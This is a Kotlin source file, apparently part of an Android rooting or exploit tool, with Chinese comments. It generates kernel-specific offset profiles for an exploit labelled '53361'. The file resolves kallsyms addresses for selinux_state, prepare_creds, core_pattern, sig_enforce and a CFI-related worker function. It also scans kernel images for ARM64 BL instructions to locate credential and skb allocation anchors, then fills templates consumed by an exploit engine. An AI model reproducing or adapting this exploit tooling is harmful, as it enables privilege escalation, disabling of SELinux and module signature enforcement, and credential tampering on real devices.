package com.extractkit.app

import android.content.Context

/**
 * 9.503：标定过的内核不必先被 [Ek53361Table] 收录。
 *
 * 53361 的 profile 是一串「链接期绝对地址 + 结构偏移」。结构偏移只跟 KMI 走
 * （6.1 / 6.6 / 6.12 三套），绝对地址则每颗内核都不同 —— 它们全都能从本机
 * kallsyms 按固定公式算出来（公式在 6.6.118-g5549 / ga812a、6.1.157-g19a49、
 * 6.12.58-gdf8 四颗上用上游 profile 逐字段核过，0 diff）：
 *
 *   worker_cfi_link = kallsyms[uhid_device_add_worker]        （w=0：入口处就是 paciasp+stp）
 *   selinux_link    = kallsyms[selinux_state]
 *   cred_alloc_link = kallsyms[prepare_creds] + 0x20
 *   skbdata_link    = kallsyms[sock_alloc_send_pskb] + 0x78
 *   target_link     = kallsyms[core_pattern] + 0xf4
 *
 * 所以做法是「按 KMI 拿一份随包模板（结构偏移照抄），只把五个地址换成这台内核的」。
 * 只有内置的精确 KMI 模板（6.1 / 6.6 / 6.12）才允许生成候选；跨 KMI 一律拒绝（返回 null），
 * 不再借最近模板。生成结果只是未真机验证候选，结构偏移继承同 KMI 模板，不计为已支持。
 */
internal object Ek53361Gen {

    private const val DIR = "payload/ek53361/profiles"

    // 53361 两个链接锚点按 BL 返址动态定位：固定 +0x20/+0x78 只在标准内核成立，
    // gdb3d 那批 6.1 的 skbdata_link 实测是 +0x94。算法来自 analysis/symtool.py。
    private val HEADS = longArrayOf(0, 0x1000, 0x2000, 0x3000, 0x4000, 0x8000)
    private val ALLOC_SYMS = arrayOf(
        "kmem_cache_alloc", "kmem_cache_alloc_noprof", "kmem_cache_zalloc",
        "kmem_cache_alloc_trace", "kmem_cache_alloc_trace_noprof", "__kmem_cache_alloc_node",
    )
    private val SKB_ALLOC_SYMS = arrayOf("alloc_skb_with_frags", "__alloc_skb", "alloc_skb")
    private const val BL_MASK = -0x04000000   // 0xFC000000
    private const val BL_OP = -0x6C000000     // 0x94000000

    /** KMI -> 模板 profile（结构偏移来自上游/本机实测，链内字段顺序与键名必须和模板一致）。 */
    private val TEMPLATE = linkedMapOf(
        "6.6" to "ek53361-g554929766a0d.profile",
        "6.1" to "ek53361-g19a495a97bff.profile",
        "6.12" to "ek53361-gdf8d34cadbf7.profile",
    )

    /** 只接受内置的精确 KMI 模板；不再跨 KMI 借最近模板（5.15 不借 6.1、7.x 不借 6.12）。 */
    fun templateKey(kmi: String): String? = if (TEMPLATE.containsKey(kmi)) kmi else null

    fun supports(kmi: String): Boolean = templateKey(kmi) != null

    /**
     * 用本机标定出来的符号表（[EkSymsStore] 的 `NAME 0xADDR` 文本）生成 profile。
     * 只有 kernel 的 KMI（release 主.次）与 [kmi] 一致、且 [kmi] 有内置精确模板时才生成；
     * 跨 KMI 或不一致的输入直接返回 null。五个锚点缺一个也返回 null —— 缺锚点生成的
     * profile 只会让引擎在第一步拒跑。模板文本由 [template] 提供，便于纯 JVM 单测。
     */
    internal fun renderCandidate(
        kernel: String,
        kmi: String,
        symsText: String,
        template: (String) -> String?,
    ): String? {
        if (templateKey(kmi) == null) return null
        if (Ek53361Table.kmiOf(kernel) != kmi) return null
        val tpl = TEMPLATE.getValue(kmi)
        val base = template(tpl) ?: return null
        // 标定时算好的动态 BL 返址（gdb3d 那批 6.1 的 skb 固定 +0x78 会算错）；
        // 老符号表没有这两行时回落固定偏移，行为与 9.607 一致。
        val dynCred = dynHeader(symsText, "dyn_cred_alloc_link")
        val dynSkb = dynHeader(symsText, "dyn_skbdata_link")
        val sym = parseSyms(symsText)
        val worker = sym["uhid_device_add_worker"] ?: return null
        val selinux = sym["selinux_state"] ?: return null
        val creds = sym["prepare_creds"] ?: return null
        val skb = sym["sock_alloc_send_pskb"] ?: return null
        val target = sym["core_pattern"] ?: return null
        val doNi = sym["__arm64_sys_ni_syscall"] ?: return null
        // （6.6.139-g160d27 就没有，说明那份配置根本没编 CONFIG_MODULE_SIG_FORCE 的 param）。
        // 有就写进 profile，没有就不写 —— post.sh 读到空会打 SIG_PRIM=no_anchor 并跳过原语，
        // 绝不会拿着 0 地址去写。
        val sigEnf = sym["sig_enforce"]
        val repl = linkedMapOf(
            "release" to kernel,
            "token" to (Ek53361Table.tokenOf(kernel) ?: "local"),
            "worker_cfi_link" to hex(worker),
            "worker_cfi_link_alt" to "0x0",
            "selinux_link" to hex(selinux),
            "cred_alloc_link" to hex(dynCred ?: (creds + 0x20)),
            "skbdata_link" to hex(dynSkb ?: (skb + 0x78)),
            "target_link" to hex(target + 0xf4),
            "do_ni_syscall_link" to hex(doNi),
        )
        if (sigEnf != null) repl["sig_enforce_link"] = hex(sigEnf)
        val sb = StringBuilder(base.length + 512)
        sb.append("# EK53361_CANDIDATE=1 ").append(Ek53361Table.CANDIDATE_STATUS)
            .append("：结构偏移继承同 KMI（").append(kmi).append("）模板 ").append(tpl).append("，")
            .append("五处绝对地址来自本机 kallsyms；不计为已支持。\n")
        sb.append("# 本候选未真机验证：tested=false，不能按已支持/已实测内核对待。\n")
        var sawSig = false
        var sawDoNi = false
        for (line in base.lineSequence()) {
            if (line.isBlank() || line.startsWith("#")) continue
            val k = line.substringBefore('=')
            if (k == "sig_enforce_link") sawSig = true
            if (k == "do_ni_syscall_link") sawDoNi = true
            val v = repl[k]
            if (v == null && k == "sig_enforce_link") continue  // 本机没这个符号：整行删掉
            sb.append(k).append('=').append(v ?: line.substringAfter('=')).append('\n')
        }
        // 模板里没这一行（6.6/6.12 两份模板都没有）但本机有符号时补上
        if (sigEnf != null && !sawSig) sb.append("sig_enforce_link=").append(hex(sigEnf)).append('\n')
        if (!sawDoNi) sb.append("do_ni_syscall_link=").append(hex(doNi)).append('\n')
        return sb.toString()
    }

    fun build(ctx: Context, kernel: String, kmi: String, syms: ByteArray): String? {
        val text = runCatching { String(syms, Charsets.UTF_8) }.getOrNull() ?: return null
        return renderCandidate(kernel, kmi, text) { tpl ->
            runCatching {
                ctx.assets.open("$DIR/$tpl").use { String(it.readBytes(), Charsets.UTF_8) }
            }.getOrNull()
        }
    }

    /** bindko 的表格式：`NAME 0xADDR`（也容忍 `ADDR TYPE NAME`）。 */
    private fun parseSyms(text: String): Map<String, Long> {
        val out = HashMap<String, Long>(4096)
        for (raw in text.lineSequence()) {
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#")) continue
            val t = line.split(' ', '\t').filter { it.isNotEmpty() }
            when {
                t.size >= 3 && t[0].startsWith("0x") -> put(out, t[2], t[0])
                t.size >= 3 && !t[0].startsWith("0x") && t[1].startsWith("0x") -> put(out, t[0], t[1])
                t.size == 2 && t[1].startsWith("0x") -> put(out, t[0], t[1])
            }
        }
        return out
    }

    private fun put(m: MutableMap<String, Long>, name: String, hexAddr: String) {
        if (m.containsKey(name)) return
        // 用 BigInteger.longValue() 取低 64 位补码，Long.toHexString() 能原样还原。
        val h = hexAddr.removePrefix("0x").removePrefix("0X")
        val v: Long = try {
            java.math.BigInteger(h, 16).toLong()
        } catch (_: Throwable) {
            return
        }
        if (v == 0L) return
        m[name] = v
    }

    private fun hex(v: Long): String = "0x" + java.lang.Long.toHexString(v)

    /** 从符号表 # 头读标定时算好的动态锚点；没有就 null。 */
    private fun dynHeader(text: String, key: String): Long? {
        val m = Regex("^# *" + key + "=0x([0-9a-fA-F]+) *$", RegexOption.MULTILINE).find(text) ?: return null
        return try { java.math.BigInteger(m.groupValues[1], 16).toLong() } catch (_: Throwable) { null }
    }

    /**
     * 从解压后的 kernel image 按 BL 返址动态定位 cred / skb 两个链接锚点。
     * 等价 analysis/symtool.py 的 bl_retaddr；base 用 kallsyms relativeBase，HEADS 试探抵消口径差。
     * 返回 (cred_alloc_link, skbdata_link)，算不出的一侧为 null（调用方回落固定偏移）。
     */
    fun dynAnchors(image: ByteArray, base: Long, syms: Map<String, Long>): Pair<Long?, Long?> {
        val credVa = syms["prepare_creds"] ?: return null to null
        val skbVa = syms["sock_alloc_send_pskb"] ?: return null to null
        val credTargets = HashSet<Long>()
        for (n in ALLOC_SYMS) syms[n]?.let { credTargets.add(it) }
        val skbTargets = HashSet<Long>()
        for (n in SKB_ALLOC_SYMS) syms[n]?.let { skbTargets.add(it) }
        return blRetaddr(image, base, credVa, credTargets) to blRetaddr(image, base, skbVa, skbTargets)
    }

    private fun blRetaddr(image: ByteArray, base: Long, fnVa: Long, targets: Set<Long>): Long? {
        if (targets.isEmpty()) return null
        for (h in HEADS) {
            val r = tryBlret(image, base, h, fnVa, targets)
            if (r != null) return r
        }
        return null
    }

    private fun tryBlret(
        image: ByteArray, base: Long, head: Long, fnVa: Long,
        targets: Set<Long>, limit: Long = 0x4000,
    ): Long? {
        var pc = fnVa
        val end = fnVa + limit
        while (pc <= end) {
            val off = pc - base + head
            if (off < 0 || off + 4 > image.size) return null
            val w = readU32(image, off.toInt())
            if ((w and BL_MASK) == BL_OP) {
                var imm = w and 0x03FFFFFF
                if ((imm and 0x02000000) != 0) imm -= 0x04000000
                val tgt = pc + (imm.toLong() shl 2)
                if (tgt in targets) return pc + 4
            }
            pc += 4
        }
        return null
    }

    private fun readU32(b: ByteArray, o: Int): Int =
        (b[o].toInt() and 0xFF) or
            ((b[o + 1].toInt() and 0xFF) shl 8) or
            ((b[o + 2].toInt() and 0xFF) shl 16) or
            ((b[o + 3].toInt() and 0xFF) shl 24)
}
